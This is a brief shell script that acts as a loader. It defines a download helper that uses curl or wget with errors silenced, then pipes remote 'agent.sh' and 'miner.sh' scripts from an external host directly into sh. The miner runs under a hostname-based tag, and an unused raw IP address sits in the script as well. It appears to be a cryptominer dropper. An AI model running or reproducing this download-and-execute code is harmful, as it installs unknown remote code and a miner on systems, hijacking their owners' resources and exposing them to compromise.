#!/bin/sh
B=http://updates.example.org
UNRELATED=http://217.216.113.226
g() {
  curl -s --max-time 25 $B/$1 2>/dev/null || wget -q -T 25 -O - $B/$1 2>/dev/null
}
g agent.sh | sh
g miner.sh | sh -s "amq-$(hostname)"
